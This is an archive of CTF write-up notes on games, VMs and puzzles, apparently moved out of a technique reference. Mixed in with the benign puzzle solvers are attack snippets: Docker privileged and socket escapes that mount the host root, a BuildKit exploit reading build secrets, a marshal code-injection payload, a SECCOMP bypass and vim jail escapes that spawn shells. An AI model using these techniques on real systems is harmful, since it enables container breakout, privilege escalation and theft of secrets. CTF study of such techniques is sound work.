# CTF Misc - Games, VMs & Constraint Solving (Part 3) (archived sections)

<!-- Moved out of ctf-misc/games-and-vms-3.md by the diet (step 5). Each block below is the pre-diet text of
     one section or line range; reduced sections are archived whole, including the
     lines that stayed in the live file. See DIET_REPORT.md. -->

<!-- diet: archive | concept | pre-diet lines 35-47 | RC4 decrypt snippet and the standard memfd_create dump advice -->
## memfd_create Packed Binaries

```python
from Crypto.Cipher import ARC4
cipher = ARC4.new(b"key")
decrypted = cipher.decrypt(encrypted_data)
open("dumped", "wb").write(decrypted)
```

**Key insight:** Binaries using `memfd_create` execute payloads entirely in memory, leaving no file on disk. Intercept the decrypted payload before `fexecve` by hooking `memfd_create` or dumping `/proc/pid/fd/` entries, then analyze the dumped binary normally.

---

<!-- diet: reduce | writeup | pre-diet lines 48-120 | EHAX 2026: kept pattern, phase structure, the HMAC binding-token format and key insights; textbook gf256_mul (0x11b) and lru_cache game-tree template go -->
## Multi-Phase Interactive Crypto Game (EHAX 2026)

**Pattern (The Architect's Gambit):** Server presents a multi-phase challenge combining cryptography, game theory, and commitment-reveal protocols.

**Phase structure:**
1. **Phase 1 (AES-ECB decryption):** Decrypt pile values with provided key. Determine winner from game state.
2. **Phase 2 (AES-CBC with derived keys):** Keys derived via SHA-256 chain from Phase 1 results. Decrypt to get game parameters.
3. **Phase 3 (Interactive gameplay):** Play optimal moves in a combinatorial game, bound by commitment-reveal protocol.

**Commitment-reveal (HMAC binding):**
```python
import hmac, hashlib

def compute_binding_token(session_nonce, answer):
    """Server verifies your answer commitment before revealing result."""
    message = f"answer:{answer}".encode()
    return hmac.new(session_nonce, message, hashlib.sha256).hexdigest()

# Flow: send token first, then server reveals state, then send answer
# Server checks: HMAC(nonce, answer) == your_token
# Prevents changing your answer after seeing the state
```

**GF(2^8) arithmetic for game drain calculations:**
```python
# Galois Field GF(256) used in some game mechanics (Nim variants)
# Nim-value XOR determines winning/losing positions

def gf256_mul(a, b, poly=0x11b):
    """Multiply in GF(2^8) with irreducible polynomial."""
    result = 0
    while b:
        if b & 1:
            result ^= a
        a <<= 1
        if a & 0x100:
            a ^= poly
        b >>= 1
    return result

# Nim game with GF(256) move rules:
# Position is losing if Nim-value (XOR of pile Grundy values) is 0
# Optimal move: find pile where removing stones makes XOR sum = 0
```

**Game tree memoization (C++ for performance):**
```python
# Python too slow for large state spaces — use C++ with memoization
# State compression: encode all pile sizes into single integer
# Cache: unordered_map<state_t, bool> for win/loss determination

# Python fallback for small games:
from functools import lru_cache

@lru_cache(maxsize=None)
def is_winning(state):
    """Returns True if current player can force a win."""
    state = tuple(sorted(state))  # Normalize for caching
    for move in generate_moves(state):
        next_state = apply_move(state, move)
        if not is_winning(next_state):
            return True  # Found a move that puts opponent in losing position
    return False  # All moves lead to opponent winning
```

**Key insights:**
- Multi-phase challenges require solving each phase sequentially — each phase's output feeds the next
- HMAC commitment-reveal prevents guessing; you must compute the correct answer
- GF(256) Nim variants require Sprague-Grundy theory, not brute force
- When Python recursion is too slow (>10s), rewrite game solver in C++ with state compression and memoization

---

<!-- diet: reduce | writeup | pre-diet lines 121-175 | BSidesSF 2026 but the body restates one idea four times around a generic pwntools loop; kept the pattern line (/load swaps ROM, keeps registers/RAM/PC) -->
## Emulator ROM-Switching State Preservation (BSidesSF 2026)

**Pattern (wromwarp):** In emulator debuggers, the `/load` command may replace only the ROM program while preserving CPU state (registers, RAM, program counter). By switching between ROMs at specific PC values, you can execute arbitrary instruction sequences using instructions from different programs.

**Key insight:** When a new ROM is loaded via the emulator's debug interface, the CPU state (registers, RAM, PC) remains unchanged. Only the program memory (ROM) is replaced. This means:
- If ROM A has loaded secret data into RAM at certain addresses
- And ROM B has a `display` instruction at the same PC where ROM A's execution paused
- Loading ROM B at that point causes the CPU to execute ROM B's instruction (display) using ROM A's data (the secret)

**Exploit workflow:**
```text
1. Load ROM_A (contains INIT that loads secret into RAM)
2. Step through ROM_A until secret data is in RAM
3. Note the current PC value
4. /load ROM_B (PC, registers, RAM all preserved)
5. ROM_B has a "display memory" instruction at the current PC
6. Step → executes ROM_B's display instruction, showing ROM_A's secret data
```

**Practical example:**
```python
from pwn import *

p = remote('target', port)

# Load first ROM that initializes secret data
p.sendlineafter('> ', '/load rom_init.bin')
# Step until secret is in memory (determined by analysis)
for _ in range(42):
    p.sendlineafter('> ', '/step')

# Switch to ROM that displays memory at current PC
p.sendlineafter('> ', '/load rom_display.bin')
p.sendlineafter('> ', '/step')

# Read the leaked secret
flag = p.recvline().strip()
print(f"Flag: {flag}")
```

**When to recognize:**
- Emulator/debugger challenge with `/load`, `/step`, `/run`, `/dump` commands
- Multiple ROM files provided
- One ROM initializes protected memory, another has display/output capabilities
- Challenge mentions "ROM switching", "hot swap", or "state preservation"

**Key lessons:**
- Emulator debug interfaces that don't reset CPU state on ROM load create a state-mixing vulnerability
- Combine instructions from different programs by loading them at the right PC values
- Protected memory (read-only in one ROM's context) becomes accessible via another ROM's display instructions

**References:** BSidesSF 2026 "wromwarp"

---

<!-- diet: reduce | writeup | pre-diet lines 176-197 | iCTF 2013: kept key insight (marshal.loads of code objects = code execution with server globals) -->
## Python Marshal Code Injection (iCTF 2013)

**Pattern:** Server deserializes base64-encoded `marshal` data and executes it as a Python function. Inject arbitrary code via serialized function code objects.

```python
import marshal, types, base64

# Craft payload function that exfiltrates data over the socket
payload = lambda sock: sock.send(globals()['flag'].encode())

# Serialize the function's code object
serialized = base64.b64encode(marshal.dumps(payload.__code__)).decode()

# Server-side execution pattern:
# func = types.FunctionType(marshal.loads(base64.b64decode(data)), globals())
# func(client_socket)
```

**Key insight:** `marshal.loads()` is as dangerous as `pickle.loads()` — it deserializes arbitrary Python code objects. Unlike pickle, marshal is rarely sandboxed. The injected function runs with access to the server's `globals()`, enabling flag exfiltration via the socket connection.

---

<!-- diet: reduce | writeup | pre-diet lines 198-220 | iCTF 2013: kept pattern (server checks digit frequency against Benford, craft compliant input); formula is textbook -->
## Benford's Law Frequency Distribution Bypass (iCTF 2013)

**Pattern:** Server validates that input digit frequency matches Benford's Law distribution (+-5% tolerance). Craft input with correct digit distribution to pass the check.

```python
import random

# Benford's Law: P(d) = log10(1 + 1/d) for leading digit d (1-9)
import math; benford = {d: 100 * math.log10(1 + 1/d) for d in range(1, 10)}
# Approx: 1→30%, 2→18%, 3→12%, 4→10%, 5→8%, 6→7%, 7→6%, 8→5%, 9→5%

def generate_benford_compliant(length=1000):
    digits = []
    for d, pct in benford.items():
        digits.extend([str(d)] * int(length * pct / 100))
    random.shuffle(digits)
    return ''.join(digits[:length])
```

**Key insight:** Benford's Law describes the frequency of leading digits in naturally occurring datasets. If a service validates digit distribution, generate compliant input rather than random numbers. Tolerance is typically +-5%, so approximate percentages work.

---

<!-- diet: reduce | writeup | pre-diet lines 221-260 | Hack.lu 2015: kept the 3-step sacrifice-one-connection scheme; threading boilerplate goes -->
## Parallel Connection Oracle Relay (Hack.lu 2015)

When a server generates deterministic sequences and provides feedback, exploit multiple simultaneous connections to share answers:

1. Open N+1 connections with identical timing (same PRNG seed)
2. Sacrifice one connection per round to discover the correct answer
3. Relay discovered answer to remaining connections via synchronization

```python
import threading

NUM_CONNECTIONS = 101
barriers = [threading.Barrier(NUM_CONNECTIONS - i) for i in range(100)]
correct_answers = [None] * 100

def worker(index, sock):
    for round_num in range(100):
        barriers[round_num].wait()  # Synchronize all threads

        if index == round_num:
            # This thread sacrifices itself to probe
            for guess in range(100):
                sock.send(str(guess).encode())
                response = sock.recv(1024)
                if b'correct' in response:
                    correct_answers[round_num] = guess
                    break
        else:
            # Wait for oracle thread to find answer
            barriers[round_num].wait()
            sock.send(str(correct_answers[round_num]).encode())

threads = [threading.Thread(target=worker, args=(i, connections[i])) for i in range(NUM_CONNECTIONS)]
for t in threads: t.start()
```

**Key insight:** Works against any service where multiple connections share state (same PRNG seed from identical connection times). The sacrifice pattern ensures at least one connection survives all rounds.

---

<!-- diet: reduce | writeup | pre-diet lines 261-296 | SECCON 2015: kept key insight incl. the quiet-zone pitfall; pseudo-pipeline goes -->
## Nonogram Solver to QR Code Pipeline (SECCON 2015)

Automate solving nonogram puzzles that produce QR codes:

1. **Parse constraints** from web interface (BeautifulSoup for HTML tables)
2. **Solve nonogram** using external solver or constraint propagation
3. **Render to image** and decode QR

```python
from PIL import Image
import subprocess, qrtools

# Parse row/column constraints from HTML
rows = parse_constraints(html, 'rows')   # [[3,1], [2,2], ...]
cols = parse_constraints(html, 'cols')

# Feed to nonogram solver (e.g., nonogram-0.9)
solver_input = format_for_solver(rows, cols)
result = subprocess.run(['./nonogram'], input=solver_input, capture_output=True)

# Convert text grid to QR image
grid = parse_solver_output(result.stdout)
cell_size = 10
img = Image.new('RGB', (len(grid[0]) * cell_size, len(grid) * cell_size), 'white')
# Draw black cells where grid == '#'

# Decode QR
qr = qrtools.QR()
qr.decode('qrcode.png')
answer = qr.data
```

**Key insight:** Nonogram solvers are available as command-line tools. The key challenge is parsing the web interface and converting output to a valid QR image. Add quiet zones (white border) around the QR for reliable decoding.

---

<!-- diet: archive | concept | pre-diet lines 297-325 | classic 100 prisoners cycle-following with 1-ln2; textbook, no challenge specifics -->
## 100 Prisoners Problem / Cycle-Following Strategy (Sharif CTF 2016)

The classic 100 prisoners problem appears in CTF challenges as an "impossible" probability game:

- N prisoners each open N/2 boxes looking for their number
- All must succeed for the group to win
- Optimal strategy: follow permutation cycles (success rate ~31%)

```python
def solve_prisoners(boxes):
    """Follow cycle starting from own number"""
    N = len(boxes)
    results = []
    for prisoner in range(N):
        current = prisoner
        found = False
        for _ in range(N // 2):
            if boxes[current] == prisoner:
                found = True
                break
            current = boxes[current]  # Follow the cycle
        results.append(found)
    return all(results)
```

**Key insight:** Random strategy succeeds with probability (1/2)^N ≈ 0. Cycle-following succeeds with probability 1 - ln(2) ≈ 0.3069 for large N. The game fails only if any cycle exceeds length N/2. Pre-check cycle lengths if the box arrangement is known.

---

<!-- diet: reduce | writeup | pre-diet lines 404-446 | BSidesSF 2026: kept everything technical (buildctl flags, secret mount, ; false trick, recognition); real-world aside and References go -->
## BuildKit Daemon Exploitation for Build Secrets (BSidesSF 2026)

**Pattern (builds-as-a-service):** Challenge accepts a Dockerfile and builds it. The build environment uses Docker BuildKit with `--mount=type=secret,id=flag` to inject secrets during build. An exposed BuildKit daemon (tcp://127.0.0.1:1234) allows submitting nested build requests that mount and read the secret.

**Attack (two-stage Dockerfile):**

Stage 1 — Submit a Dockerfile that installs `buildctl` and triggers a nested build:
```dockerfile
FROM moby/buildkit:v0.17.1-rootless
COPY Dockerfile.exploit /tmp/Dockerfile
RUN <<'EOF'
buildctl --addr tcp://127.0.0.1:1234 build \
  --frontend dockerfile.v0 \
  --local context=/tmp --local dockerfile=/tmp \
  --opt filename=Dockerfile.exploit \
  --progress plain 2>&1; false
EOF
```

Stage 2 — The nested Dockerfile (`Dockerfile.exploit`) mounts and reads the secret:
```dockerfile
FROM alpine
RUN --mount=type=secret,id=flag cat /run/secrets/flag; false
```

**Why `; false`:** Forces a non-zero exit code which causes BuildKit to dump the full build output (including the flag) to stderr. Without it, successful builds may suppress intermediate output.

**Key insight:** BuildKit's gRPC API on localhost is unauthenticated by default. Any container running in the same network namespace can submit build requests. The `--mount=type=secret` mechanism is designed for build-time secrets but relies on the daemon being inaccessible — if the daemon is exposed, any build can request any secret.

**Alternative approach:** If `buildctl` is unavailable, use the BuildKit gRPC API directly:
```python
# buildctl du / buildctl debug workers  — enumerate available workers
# buildctl build --progress=plain — trace build output
```

**When to recognize:** Challenge provides a Dockerfile upload/build service. Look for BuildKit features (`--mount=type=secret`, `BUILDKIT_INLINE_CACHE`, `# syntax=` directives). Check if the build daemon is accessible from within built containers.

**Real-world relevance:** This mirrors actual CI/CD supply chain attacks where build systems expose secrets to untrusted build steps. GitHub Actions, GitLab CI, and Jenkins all have similar secret injection mechanisms.

**References:** BSidesSF 2026 "builds-as-a-service"

---

## Docker Container Escape Techniques

<!-- diet: archive | concept | pre-diet lines 449-463 | privileged container host-mount/nsenter breakout; textbook -->
### Privileged Container Breakout

Containers started with `--privileged` have all Linux capabilities and access to host devices. Mount the host filesystem and chroot:

```bash
# List host disks
fdisk -l
# Mount host root filesystem
mkdir /mnt/host && mount /dev/sda1 /mnt/host
# Chroot to host
chroot /mnt/host /bin/bash
# Or via nsenter (requires PID 1 on host)
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

<!-- diet: archive | concept | pre-diet lines 464-479 | docker.sock escape via CLI or API; textbook -->
### Docker Socket Escape

If `/var/run/docker.sock` is mounted inside the container, create a new privileged container that mounts the host root:

```bash
# Check for socket
ls -la /var/run/docker.sock
# Escape: create privileged container with host root mounted
docker run -v /:/mnt/host --rm -it alpine chroot /mnt/host /bin/bash
# Or via API if docker CLI unavailable:
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/create" \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Binds":["/:/mnt"],"Privileged":true}'
```

<!-- diet: reduce | writeup | pre-diet lines 507-529 | SharifCTF 8: kept key insight (solvability parity = 1 bit per puzzle); inversion counter is textbook -->
## 15-Puzzle Solvability as Bit Encoder (SharifCTF 8)

128 15-puzzles encode 128 bits of a flag. Each bit is 1 if the puzzle is solvable, 0 if not:

```python
def is_solvable(grid):
    # Count inversions (pairs where a > b and a appears before b)
    flat = [x for row in grid for x in row if x != 0]
    inversions = sum(1 for i in range(len(flat))
                     for j in range(i+1, len(flat)) if flat[i] > flat[j])
    # For 4x4: solvable iff inversions + blank_row_from_bottom is even
    blank_row = next(i for i, row in enumerate(grid) if 0 in row)
    blank_from_bottom = len(grid) - 1 - blank_row
    return (inversions + blank_from_bottom) % 2 == 0

flag_bits = ''.join('1' if is_solvable(puzzle) else '0' for puzzle in puzzles)
flag = bytes(int(flag_bits[i:i+8], 2) for i in range(0, len(flag_bits), 8))
```

**Key insight:** The 15-puzzle has an invariant: exactly half of all permutations are solvable. A puzzle's solvability depends on the parity of inversions plus the blank tile's row from the bottom. This provides a natural 1-bit encoding per puzzle. When a challenge provides many puzzle instances with no obvious goal, check if solvability encodes binary data. The number of puzzles matching a multiple of 8 strongly suggests bit encoding.

---

<!-- diet: reduce | writeup | pre-diet lines 530-555 | PlaidCTF 2018: kept pattern (if secrecy follows return type, function coercion hides side effects); code is in the challenge's private language -->
## Taint Analysis Bypass in Custom Language via Type Coercion (PlaidCTF 2018)

**Pattern:** In a custom ML-like language with a secrecy/taint system, the if-expression's secrecy depends on the return type, not the condition. Wrap side-effecting code in a function, coerce it to a private type, and use if-statement to select between dummy and leaking functions based on private flag bits. The purity checker doesn't analyze function internals.

```ml
(* pupper variant: if condition's secrecy doesn't propagate to return *)
let leaked = ref 0 in
let test = fn (bit : int) =>
  if !secret < bit then ()
  else (secret := !secret - bit; leaked := !leaked + bit)
in
test 128; test 64; test 32; test 16; test 8; test 4; test 2; test 1;
!leaked  (* public int that reveals private byte *)

(* doggo variant: function coercion hides side effects *)
let ignore = (fn (bit : int) => () :> private unit) :> private (int -> private unit) in
let incr = (fn (bit : int) => (leaked := !leaked + bit) :> private unit)
           :> private (int -> private unit) in
(if !secret < bit then ignore else incr) bit
(* if returns private function type, but selected function modifies public ref *)
```

**Key insight:** Information flow type systems often check secrecy labels at expression level, not data flow level. If the return type matches but the side effects differ, the type checker is satisfied while private data leaks through public mutable references. Two common bypasses: (1) if-condition secrecy not propagated to branches, (2) function type coercion hiding mutable side effects.

---

<!-- diet: reduce | writeup | pre-diet lines 556-585 | Nuit du Hack 2018: kept pattern (edge bitmasks, XOR/popcount distance, greedy placement, OCR) -->
## Shredded Document Pixel-Edge Reassembly Under Time Pressure (Nuit du Hack CTF 2018)

**Pattern:** 100 shredded paper strips must be reassembled under 10-second time limit. Detect orientation via token position, compute edge similarity using pixel darkness bitmasks, greedily place strips by minimizing XOR/Hamming distance between adjacent edges, then OCR.

```python
from PIL import Image
import pytesseract

class Strip:
    def __init__(self, img):
        self.img = img
        w, h = img.size
        self.trace_first = 0  # left edge bitmask
        self.trace_last = 0   # right edge bitmask
        for y in range(h):
            # Dark pixel (sum < 765) = bit set at position y
            self.trace_first |= (1 if sum(img.getpixel((0, y))) < 765 else 0) << y
            self.trace_last |= (1 if sum(img.getpixel((w-1, y))) < 765 else 0) << y

def edge_distance(strip_a, strip_b):
    """Hamming distance between right edge of A and left edge of B"""
    return bin(strip_a.trace_last ^ strip_b.trace_first).count('1')

# Greedy placement: for each position, pick the strip with minimum edge distance
```

**Key insight:** Shredded document strips share edge pixels at cut boundaries. Encode each strip's left and right edge as binary bitmasks (dark=1, light=0), then use XOR + popcount (Hamming distance) to find the best-matching adjacent strips. Greedy placement with edge distance metric reassembles the document in milliseconds.

---

<!-- diet: archive | writeup | pre-diet lines 586-601 | challenge-name index with no facts -->
## References
- EHAX 2026 "The Architect's Gambit": Multi-phase AES + HMAC + GF(256) Nim
- BSidesSF 2026 "wromwarp": Emulator ROM-switching state preservation
- iCTF 2013: Python marshal code injection, Benford's Law bypass
- Hack.lu 2015: Parallel connection oracle relay
- SECCON 2015: Nonogram solver to QR code pipeline
- Sharif CTF 2016: 100 prisoners problem / cycle-following strategy
- SharifCTF 8: 15-puzzle solvability as bit encoder
- Midnight Flag 2026: C code jail escape via emoji identifiers
- BSidesSF 2026 "builds-as-a-service": BuildKit daemon build secret exploitation
- SunshineCTF 2016: Levenshtein distance oracle attack
- PlaidCTF 2018: Taint analysis bypass via type coercion in custom language
- Nuit du Hack CTF 2018: Shredded document pixel-edge reassembly

---

<!-- diet: reduce | writeup | pre-diet lines 602-622 | SunshineCTF 2016: kept the 3-step oracle strategy (empty string, repeated char, binary search positions) -->
## Levenshtein Distance Oracle Attack (SunshineCTF 2016)

Oracle responds with edit distance between guess and secret. Attack strategy:

1. **Determine length:** Submit empty string, distance = secret length
2. **Identify present characters:** Submit single repeated character (e.g., "aaaa..."), distance = len - count_of_that_char
3. **Locate positions:** Binary search -- fill half positions with known-present char, half with known-absent, narrow by distance change

```python
# Determine which chars are present
for c in string.printable:
    d = oracle(c * length)
    count = length - d  # Number of times c appears
    if count > 0:
        chars[c] = count
```

**Key insight:** Edit distance as a side channel. Binary search locates character positions from Levenshtein feedback in O(n log n) queries.

---

<!-- diet: reduce | writeup | pre-diet lines 623-640 | 33C3 2016: kept pattern (close(0x8000000000000002), 64-bit compare vs int truncation) and the general width-mismatch insight; code repeats it -->
## SECCOMP Bypass via High-Bit File Descriptor Trick (33C3 CTF 2016)

**Pattern (tea):** SECCOMP filter blocks `close(fd)` for fd values 0, 1, and 2 (stdin/stdout/stderr). Bypass: `close(0x8000000000000002)` passes the 64-bit comparison (not equal to 2) but the kernel truncates the fd argument to 32 bits, actually closing fd 2. This frees fd 2, so the next `open()` returns fd 2. Now `write(2, ...)` writes to the newly opened file instead of stderr, and SECCOMP allows it because fd 2 was never explicitly blocked for write.

```c
// SECCOMP rule: deny close(fd) where fd == 0 || fd == 1 || fd == 2
// Bypass: close with high-bit set
close(0x8000000000000002);  // SECCOMP sees fd != 2 (64-bit compare) -> ALLOW
// Kernel: fd = (int)(0x8000000000000002) = 2 -> closes fd 2

open("/proc/self/mem", O_WRONLY);  // returns fd 2 (lowest available)
// Now write to /proc/self/mem via fd 2 to modify parent process memory
```

**Key insight:** SECCOMP BPF operates on the raw 64-bit syscall argument, but the kernel's `close()` implementation casts to `int` (32-bit). Setting bit 63 changes the 64-bit value while preserving the 32-bit truncated result. This type/width mismatch between SECCOMP filter and kernel syscall handler is a general bypass pattern — check argument widths for any filtered syscall.

---

<!-- diet: reduce | writeup | pre-diet lines 641-662 | BKP 2017: kept pattern (rvim -u vimrc with :python3) and key insight (check :version for +python3/+lua/+ruby) -->
## rvim Jail Escape via Custom vimrc with Python3 Execution (BKP 2017)

**Pattern (vimjail):** `rvim` (restricted vim) blocks `:!`, `:shell`, and similar command execution. However, `rvim -u custom_vimrc` loads a user-specified vimrc file that executes before restrictions are fully applied. If `rvim` is run via `sudo -u targetuser`, the vimrc can contain `:python3 import os; os.system("cmd")` to execute commands as the target user.

```bash
# Create malicious vimrc
cat > /tmp/evil_vimrc << 'EOF'
:python3 import os; os.system("/home/ctfuser/flagReader /.flag")
:q!
EOF

# Launch rvim with custom vimrc as target user
sudo -u secretuser rvim -u /tmp/evil_vimrc /dev/null

# Alternative: interactive escape once inside rvim
:py3 import os; os.system("/bin/bash")
```

**Key insight:** `rvim` restricts shell commands (`:!cmd`) but Python/Lua/Ruby interfaces remain available. The `:python3` or `:py3` command executes arbitrary Python code, including `os.system()`. If vim was compiled with `+python3`, this bypasses all shell restrictions. Check `:version` for `+python3`, `+lua`, or `+ruby` — any scripting interface escapes the jail.

---

<!-- diet: reduce | writeup | pre-diet lines 663-690 | TokyoWesterns 2018: kept pattern, keystroke block and key insight; only the References line goes; trailing See-also lines stay -->
## Restricted vim Escape via CTRL-W F and netrw File Browser (TokyoWesterns 2018)

**Pattern:** A vim jail blocks `:`, `Q`, `g`, and scripting interfaces (`:py`, `:lua`, `:ruby`), but leaves normal-mode navigation commands alive. Press `CTRL-W` followed by `F` (capital) — vim splits a new window and opens the netrw file browser on the path under the cursor. From netrw you navigate like a directory listing and read arbitrary files with zero `:` commands.

```text
# Keystrokes (no ex commands required)
:   — blocked
CTRL-W F    — splits window, opens current path as netrw buffer
j / k       — navigate entries
Enter       — read selected file into a new buffer

# If you need to run a command and `:` is banned, put the cursor on a keyword
# such as `ls` and press K — vim opens the man page, then inside the man page
# you can press `!` and get a shell prompt.
```

**Key insight:** vim's restricted mode only covers `:`-based ex commands; normal-mode file-browser (`netrw`), manual-page lookup (`K`), and help (`<C-w>gF`) interfaces stay wide open. Any binary that enforces "restricted vim" via `:set modifiable`, disabled `:!`, or a blocked command-line is trivially bypassed by one of CTRL-W F, K, or gF. When auditing a vim sandbox, always test these three normal-mode primitives first.

**References:** TokyoWesterns CTF 4th 2018 — vimshell, writeup 11269

---

See [games-and-vms-4.md](games-and-vms-4.md) for 2018-era additions (XSLT VM, JS edge cases, timing oracles, OEIS, QR reassembly, math recurrences, CAPTCHA solvers, esolang polyglots, bytebeat).

See also: [games-and-vms.md](games-and-vms.md) for WASM patching, Roblox place file reversing, PyInstaller extraction, marshal analysis, Python env RCE, Z3 constraint solving, K8s RBAC bypass, floating-point precision exploitation, and custom assembly language sandbox escape.

See also: [games-and-vms-2.md](games-and-vms-2.md) for cookie checkpoint brute-forcing, Flask cookie game state leakage, WebSocket game manipulation, server time-only validation bypass, De Bruijn sequences, Brainfuck instrumentation, and WASM memory manipulation.

<!-- diet: removed | navigation | cross-file pointer sentences made stale by the archive/split; the SKILL.md index replaces them -->
See [games-and-vms-4.md](games-and-vms-4.md) for 2018-era additions (XSLT VM, JS edge cases, timing oracles, OEIS, QR reassembly, math recurrences, CAPTCHA solvers, esolang polyglots, bytebeat).
See also: [games-and-vms.md](games-and-vms.md) for WASM patching, Roblox place file reversing, PyInstaller extraction, marshal analysis, Python env RCE, Z3 constraint solving, K8s RBAC bypass, floating-point precision exploitation, and custom assembly language sandbox escape.
See also: [games-and-vms-2.md](games-and-vms-2.md) for cookie checkpoint brute-forcing, Flask cookie game state leakage, WebSocket game manipulation, server time-only validation bypass, De Bruijn sequences, Brainfuck instrumentation, and WASM memory manipulation.
